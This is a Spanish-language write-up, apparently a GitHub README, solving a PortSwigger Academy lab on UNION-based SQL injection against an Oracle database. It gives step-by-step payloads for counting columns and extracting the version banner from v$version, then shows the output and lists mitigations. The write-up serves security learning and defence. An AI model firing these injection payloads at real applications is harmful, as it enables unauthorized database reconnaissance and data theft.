# SQL Injection — Consulta del tipo y versión de la base de datos (Oracle)

> 🇬🇧 [English version](en/README.md)


> **Lab de PortSwigger Web Security Academy** · Categoría: SQL injection · Dificultad: *Practitioner*
> Estado: ✅ **Resuelto**

<img width="541" height="129" alt="image" src="https://github.com/user-attachments/assets/57eac348-5515-49de-ada5-9b5f61295e33" />

🔗 [Lab original](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle)

---

## 📋 Resumen

Este lab contiene una vulnerabilidad de **inyección SQL** en el parámetro `category` del filtro de productos. El objetivo es demostrar el impacto de la vulnerabilidad **mostrando la versión de la base de datos**, que en este caso corre sobre **Oracle**.

Para resolverlo se usa un ataque **UNION-based** que recupera la cadena de versión desde la tabla propia de Oracle `v$version`.

---

## 🎯 Objetivo

Realizar un ataque de inyección SQL que recupere y muestre en la respuesta la cadena con el tipo y la versión de la base de datos.

---

## 🔍 La vulnerabilidad

La aplicación filtra los productos por categoría mediante una petición como:

```
GET /filter?category=Gifts
```

Internamente, el valor del parámetro se concatena directamente dentro de una consulta SQL, algo equivalente a:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Al no sanitizar ni parametrizar la entrada, podemos **cerrar la cadena** con una comilla simple (`'`) e inyectar nuestro propio SQL.

---

## 🛠️ Metodología

### 1. Confirmar el punto de inyección

Se introduce una comilla simple en el parámetro para comprobar que rompe la consulta y provoca un error:

```
/filter?category='
```

### 2. Determinar el número de columnas

En un ataque UNION, el `SELECT` inyectado debe tener **el mismo número de columnas** que la consulta original. Se prueba incrementando columnas hasta que la respuesta deja de dar error:

```sql
' UNION SELECT NULL FROM dual--
' UNION SELECT NULL,NULL FROM dual--   ✅ (2 columnas)
```

> ⚠️ **Particularidad de Oracle:** toda sentencia `SELECT` necesita una cláusula `FROM`. Cuando no se consulta una tabla real se usa la tabla ficticia `dual`.

La consulta funciona con **2 columnas**.

### 3. Identificar columnas que aceptan texto

Se comprueba qué columna admite valores de tipo cadena (para poder volcar ahí el texto de la versión):

```sql
' UNION SELECT 'a',NULL FROM dual--
```

### 4. Extraer la versión desde `v$version`

Oracle expone la información de versión en la vista `v$version`. El payload final recupera el banner y lo coloca en la primera columna:

```sql
' UNION SELECT BANNER, NULL FROM v$version--
```

---

## 🚀 Payload final

```
' UNION SELECT BANNER, NULL FROM v$version--
```

URL-encoded, tal como viaja en la petición:

```
/filter?category=%27+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```

---

## 📤 Resultado

La respuesta de la aplicación incluye los banners de versión de Oracle, confirmando la explotación:

```
CORE     11.2.0.2.0     Production
NLSRTL Version 11.2.0.2.0 - Production
Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production
PL/SQL Release 11.2.0.2.0 - Production
TNS for Linux: Version 11.2.0.2.0 - Production
```

> **Lab solved** 🎉 — Base de datos: **Oracle Database 11g Express Edition 11.2.0.2.0**

---

## 🧠 Puntos clave aprendidos

- **Cada SGBD tiene su propia forma de consultar la versión.** En Oracle se usa `v$version` (o `SELECT banner FROM v$version`); en MySQL/MSSQL sería `SELECT @@version`, y en PostgreSQL `SELECT version()`.
- En **Oracle** cualquier `SELECT` requiere un `FROM`; cuando no hay tabla se recurre a `dual`.
- En un ataque **UNION** hay que casar el número de columnas y que al menos una acepte el tipo de dato que queremos extraer (texto).
- Fingerprintear la versión del SGBD es un paso de reconocimiento clave: condiciona qué sintaxis y vectores de explotación posteriores son válidos.

---

## 🛡️ Mitigación

- **Consultas parametrizadas / prepared statements:** nunca concatenar entrada del usuario en el SQL.
- **Validación y listas blancas** para parámetros con un conjunto conocido de valores (p. ej. categorías).
- **Principio de mínimo privilegio:** la cuenta de BD de la aplicación no debería tener acceso a vistas como `v$version`.
- **Gestión de errores** que no revele detalles internos de la base de datos.
- **WAF** como capa defensiva adicional (no como sustituto de las anteriores).

---

## 🗂️ Ficha técnica

| | |
|---|---|
| **Tipo** | SQL Injection (UNION-based) |
| **Parámetro vulnerable** | `category` |
| **Endpoint** | `GET /filter` |
| **SGBD** | Oracle Database 11g Express Edition 11.2.0.2.0 |
| **Tabla/vista clave** | `v$version` (+ `dual`) |
| **Columnas en la consulta** | 2 |
